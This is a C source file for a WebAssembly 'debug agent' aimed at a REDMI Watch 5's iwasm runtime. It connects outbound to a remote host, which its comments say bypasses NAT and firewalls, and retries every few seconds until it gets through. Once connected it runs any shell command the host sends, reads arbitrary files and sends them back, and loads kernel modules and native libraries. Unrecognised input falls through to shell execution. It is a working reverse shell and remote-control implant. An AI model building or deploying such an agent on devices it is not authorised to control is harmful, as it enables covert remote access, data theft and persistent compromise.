/*
 * debug_agent.c — Minimal Reverse-TCP Native Debug & Module-Loader Agent
 * targeting REDMI Watch 5 eSIM (o65m, FW 3.110.078) built-in `iwasm` (WAMR).
 *
 * Works over Bluetooth network sharing (`bt-net` / `tun0`) OR Wi-Fi (`wlan0`),
 * bypassing inbound NAT/firewall by connecting outbound to `debug_server.py`.
 *
 * All imported symbols below are verified against `vela_ap.bin`'s 691-entry
 * WAMR NativeSymbol table at VA 0x61A5E000..0x61A66000.
 *
 * Build (WASI SDK / clang --target=wasm32):
 *   clang --target=wasm32 -Os -nostdlib -Wl,--no-entry -Wl,--export=main \
 *     -Wl,--allow-undefined -o debug_agent.wasm debug_agent.c
 * Optional AOT (native Thumbv8m.main speed):
 *   wamrc --target=thumbv8m.main --bounds-checks=0 -o debug_agent.aot debug_agent.wasm
 *
 * Run on watch (via boot.sh):
 *   iwasm --interp /data/quickapp/files/com.hrv.o65m/debug_agent.wasm 192.168.1.10 9999 &
 */

#include <stdint.h>
#include <stddef.h>

/* Verified WAMR NativeSymbol imports on o65m FW 3.110.078 */
extern int socket(int domain, int type, int protocol);                 /* (iii)i */
extern int connect(int sockfd, const void *addr, uint32_t addrlen);    /* (i*i)i */
extern int send(int sockfd, const void *buf, uint32_t len, int flags); /* (i*ii)i */
extern int recv(int sockfd, void *buf, uint32_t len, int flags);       /* (i*ii)i */
extern int close(int fd);                                              /* (i)i */
extern uint32_t inet_addr(const char *cp);                             /* ($)i */
extern int open(const char *path, int oflag, void *mode_opt);          /* ($i*)i */
extern int read(int fd, void *buf, uint32_t count);                    /* (i*i)i */
extern int write(int fd, const void *buf, uint32_t count);             /* (i*i)i */
extern int dup2(int oldfd, int newfd);                                 /* (ii)i */
extern int posix_spawn(int *pid, const char *path, void *file_actions,
                       void *attrp, char *const argv[], char *const envp[]); /* (*$**$$)i */
extern int waitpid(int pid, int *status, int options);                 /* (i*i)i */
extern int insmod(const char *filename, const char *modname);          /* ($$)i */
extern int dlopen(const char *filename, int flag);                     /* ($i)i */
extern int dlsymtab(const void *symtab, int nsyms);                    /* (*i)i */
extern unsigned int sleep(unsigned int seconds);                       /* (i)i */

#define AF_INET      2
#define SOCK_STREAM  1
#define O_RDONLY     0x0001
#define O_WRONLY     0x0002
#define O_CREAT      0x0008
#define O_TRUNC      0x0020
#define RTLD_NOW     2

struct sockaddr_in_nuttx {
    uint16_t sin_family;
    uint16_t sin_port;
    uint32_t sin_addr;
    uint8_t  sin_zero[8];
};

static uint16_t htons_u16(uint16_t x) {
    return (uint16_t)((x >> 8) | (x << 8));
}

static size_t c_strlen(const char *s) {
    size_t n = 0;
    while (s[n]) n++;
    return n;
}

static int c_strncmp(const char *a, const char *b, size_t n) {
    for (size_t i = 0; i < n; i++) {
        if (a[i] != b[i] || a[i] == 0) return (unsigned char)a[i] - (unsigned char)b[i];
    }
    return 0;
}

static int c_atoi(const char *s) {
    int v = 0;
    while (*s >= '0' && *s <= '9') {
        v = v * 10 + (*s - '0');
        s++;
    }
    return v;
}

static void send_str(int fd, const char *s) {
    send(fd, s, (uint32_t)c_strlen(s), 0);
}

static void handle_exec(int sock, const char *cmdline) {
    /* Run via /bin/nsh -c "<cmdline>" redirecting stdout/stderr to a temp capture file */
    const char *out_path = "/tmp/dbg_out.txt";
    int saved_out = -1;
    int cap_fd = open(out_path, O_WRONLY | O_CREAT | O_TRUNC, (void *)0644);
    if (cap_fd >= 0) {
        dup2(cap_fd, 1);
        dup2(cap_fd, 2);
        close(cap_fd);
    }

    char *argv[4];
    argv[0] = "sh";
    argv[1] = "-c";
    argv[2] = (char *)cmdline;
    argv[3] = NULL;

    int pid = -1;
    int rc = posix_spawn(&pid, "/bin/sh", NULL, NULL, argv, NULL);
    if (rc == 0 && pid > 0) {
        int st = 0;
        waitpid(pid, &st, 0);
    }

    (void)saved_out;
    int rfd = open(out_path, O_RDONLY, NULL);
    if (rfd >= 0) {
        char buf[512];
        int n;
        while ((n = read(rfd, buf, sizeof(buf))) > 0) {
            send(sock, buf, (uint32_t)n, 0);
        }
        close(rfd);
    }
    send_str(sock, "\n---END---\n");
}

static void handle_read_file(int sock, const char *path) {
    int fd = open(path, O_RDONLY, NULL);
    if (fd < 0) {
        send_str(sock, "ERR: open failed\n---END---\n");
        return;
    }
    char buf[512];
    int n;
    while ((n = read(fd, buf, sizeof(buf))) > 0) {
        send(sock, buf, (uint32_t)n, 0);
    }
    close(fd);
    send_str(sock, "\n---END---\n");
}

static void handle_insmod(int sock, char *args) {
    char *sp = args;
    while (*sp && *sp != ' ') sp++;
    if (*sp != ' ') {
        send_str(sock, "ERR: usage: insmod <path> <modname>\n---END---\n");
        return;
    }
    *sp = '\0';
    const char *modname = sp + 1;
    int rc = insmod(args, modname);
    if (rc == 0) {
        send_str(sock, "OK: insmod succeeded\n---END---\n");
    } else {
        send_str(sock, "ERR: insmod failed\n---END---\n");
    }
}

static void handle_dlopen(int sock, const char *path) {
    int h = dlopen(path, RTLD_NOW);
    if (h != 0) {
        send_str(sock, "OK: dlopen loaded\n---END---\n");
    } else {
        send_str(sock, "ERR: dlopen returned NULL (check dlsymtab)\n---END---\n");
    }
}

int main(int argc, char **argv) {
    const char *host = (argc >= 2) ? argv[1] : "192.168.1.10";
    int port = (argc >= 3) ? c_atoi(argv[2]) : 9999;

    struct sockaddr_in_nuttx sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons_u16((uint16_t)port);
    sa.sin_addr = inet_addr(host);
    for (int i = 0; i < 8; i++) sa.sin_zero[i] = 0;

    char line[512];
    for (;;) {
        int s = socket(AF_INET, SOCK_STREAM, 0);
        if (s < 0) {
            sleep(5);
            continue;
        }
        if (connect(s, &sa, sizeof(sa)) != 0) {
            close(s);
            sleep(5);
            continue;
        }

        send_str(s, "o65m-debug-agent ready (iwasm)\n---END---\n");

        for (;;) {
            int n = recv(s, line, sizeof(line) - 1, 0);
            if (n <= 0) break;
            while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) n--;
            line[n] = '\0';
            if (n == 0) continue;

            if (c_strncmp(line, "ping", 4) == 0) {
                send_str(s, "pong\n---END---\n");
            } else if (c_strncmp(line, "quit", 4) == 0) {
                close(s);
                return 0;
            } else if (c_strncmp(line, "exec ", 5) == 0) {
                handle_exec(s, line + 5);
            } else if (c_strncmp(line, "read ", 5) == 0) {
                handle_read_file(s, line + 5);
            } else if (c_strncmp(line, "insmod ", 7) == 0) {
                handle_insmod(s, line + 7);
            } else if (c_strncmp(line, "dlopen ", 7) == 0) {
                handle_dlopen(s, line + 7);
            } else {
                handle_exec(s, line);
            }
        }
        close(s);
        sleep(3);
    }
    return 0;
}
